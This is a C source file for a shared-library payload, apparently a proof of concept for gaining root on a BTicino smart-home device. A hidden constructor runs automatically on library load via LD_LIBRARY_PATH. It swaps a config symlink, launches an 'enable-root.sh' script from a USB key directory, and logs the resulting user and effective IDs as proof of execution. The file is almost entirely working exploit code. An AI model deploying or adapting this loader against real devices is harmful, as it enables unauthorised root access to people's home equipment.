#define _GNU_SOURCE

#include <fcntl.h>
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/wait.h>
#include <unistd.h>

static int restore_normal_stack(void)
{
    static const char active[] = "/var/tmp/stack_open.xml";
    static const char normal[] = "/home/bticino/cfg/stack_open.xml";
    char temporary[128];
    int length = snprintf(temporary, sizeof(temporary),
                          "/var/tmp/.stack_open.normal.%d", (int)getpid());

    if (length <= 0 || (size_t)length >= sizeof(temporary))
        return -1;
    if (symlink(normal, temporary) != 0)
        return -1;
    if (rename(temporary, active) != 0) {
        (void)unlink(temporary);
        return -1;
    }
    return 0;
}

static int run_root_access_stage(void)
{
    static const char script[] =
        "/home/bticino/cfg/extra/usbkey_dir/lib/enable-root.sh";
    int lock;
    pid_t child;
    int child_status;

    lock = open("/var/run/.mx-root-access-started",
                O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC, 0600);
    if (lock < 0)
        return errno == EEXIST ? 0 : -1;
    (void)close(lock);

    child = fork();
    if (child < 0)
        return -1;
    if (child == 0) {
        (void)setenv("LD_LIBRARY_PATH",
                     "/usr/lib:/lib:/home/bticino/lib:/home/bticino/libcoso", 1);
        execl("/bin/sh", "/bin/sh", script, (char *)NULL);
        _exit(127);
    }
    while (waitpid(child, &child_status, 0) < 0) {
        if (errno != EINTR)
            return -1;
    }
    if (WIFEXITED(child_status) && WEXITSTATUS(child_status) == 0)
        return 0;
    return -1;
}

__attribute__((constructor, visibility("hidden")))
static void mx_root_proof(void)
{
    static const char marker_path[] =
        "/home/bticino/cfg/extra/usbkey_dir/MX_ROOT_PROOF.txt";
    char message[256];
    int length;
    int fd;
    int stack_status;
    int root_access_status;

    stack_status = restore_normal_stack();
    root_access_status = run_root_access_stage();
    length = snprintf(message, sizeof(message),
                      "MX USB LD_LIBRARY_PATH constructor executed: "
                      "pid=%d uid=%d euid=%d gid=%d egid=%d "
                      "stack_restore=%d root_access=%d\n",
                      (int)getpid(), (int)getuid(), (int)geteuid(),
                      (int)getgid(), (int)getegid(), stack_status,
                      root_access_status);
    if (length <= 0)
        return;

    fd = open(marker_path, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
    if (fd < 0)
        return;

    if ((size_t)length < sizeof(message)) {
        (void)write(fd, message, (size_t)length);
        (void)fsync(fd);
    }
    (void)close(fd);
}
